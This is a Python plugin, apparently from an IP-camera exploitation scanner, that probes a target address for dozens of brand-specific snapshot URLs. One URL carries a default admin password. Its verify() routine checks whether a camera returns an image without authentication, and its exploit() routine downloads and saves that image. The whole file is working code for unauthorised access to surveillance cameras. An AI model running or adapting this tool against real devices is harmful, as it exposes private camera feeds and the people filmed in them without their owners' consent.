"""Generic Camera Snapshot Grabber"""
import requests

from loguru import logger

from .base import POCTemplate


class CameraSnapshot(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = 'ipcamera'
        self.product_version = ''
        self.ref = ""
        self.level = POCTemplate.level.low
        self.desc = """
        Generic camera snapshot grabber.
        Tries multiple URL patterns to capture camera snapshots.
        """

        # Common snapshot URL patterns
        self.snapshot_patterns = [
            # Generic patterns
            '/snapshot.jpg',
            '/snapshot',
            '/snapshot.jpg?channel=1',
            '/cgi-bin/snapshot.cgi',
            '/cgi-bin/snapshot.cgi?channel=1',
            '/cgi-bin/currentpic.jpg',
            '/image.jpg',
            '/live/image.jpg',
            '/camera.jpg',
            '/picture.jpg',
            '/snap.jpg',
            '/img/snapshot.jpg',
            '/ISAPI/Streaming/channels/101/picture',
            '/ISAPI/Streaming/channels/1/picture',
            # Hikvision patterns
            '/ISAPI/Streaming/channels/{channel}01/picture',
            # Dahua patterns
            '/cgi-bin/snapshot.cgi?channel={channel}',
            '/cgi-bin/currentpic.jpg?channel={channel}',
            # ONVIF patterns
            '/onvif/snapshot',
            '/onvif-http/snapshot',
            # Axis patterns
            '/axis-cgi/snapshot.cgi',
            '/axis-cgi/snapshot.cgi?camera=1',
            # Sony patterns
            '/image.cgi',
            '/image.cgi?channel=1',
            # Panasonic patterns
            '/SnapshotJPEG',
            '/SnapshotJPEG?Channel=1',
            # Foscam patterns
            '/snapshot.cgi',
            '/snapshot.cgi?usr=admin&pwd=admin123',
            # Generic CGI patterns
            '/cgi-bin/viewer.cgi',
            '/cgi-bin/nph-bin/cam.jpg',
            '/cgi-bin/video.cgi?channel=1&subtype=1',
        ]

    def verify(self, ip, port=80):
        # Try to access any snapshot URL without authentication
        for pattern in self.snapshot_patterns:
            try:
                # Format {channel} placeholder, default to channel 1
                formatted_pattern = pattern.replace('{channel}', '1')
                url = f"http://{ip}:{port}{formatted_pattern}"
                r = self.session.get(
                    url=url,
                    timeout=self.config.timeout,
                    verify=False,
                    stream=True
                )

                if r.status_code == 200:
                    content_type = r.headers.get('Content-Type', '')
                    # Check if it's an image
                    if 'image' in content_type or 'jpeg' in content_type:
                        # Read first few bytes to verify
                        content = next(r.iter_content(1024), b'')
                        if content[:2] == b'\xff\xd8' or content[:8] == b'\x89PNG\r\n\x1a\n':
                            # JPEG or PNG magic bytes
                            return ip, str(port), self.product, '', '', f"{self.name}-port{port}"

            except Exception as e:
                logger.debug(f"Snapshot check error: {e}")

        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # Try to capture snapshot from multiple patterns
        res_list = []
        for pattern in self.snapshot_patterns[:10]:  # Try first 10 patterns
            try:
                # Format {channel} placeholder, default to channel 1
                formatted_pattern = pattern.replace('{channel}', '1')
                url = f"http://{ip}:{port}{formatted_pattern}"
                img_file_name = f"{ip}-{port}-snapshot-{hash(pattern) & 0xFFFF:04x}.jpg"
                if self._snapshot(url, img_file_name):
                    res_list.append(1)
                    break  # Got one snapshot, that's enough
            except Exception as e:
                logger.debug(f"Snapshot capture error: {e}")

        return sum(res_list)


POCTemplate.register_poc(CameraSnapshot)
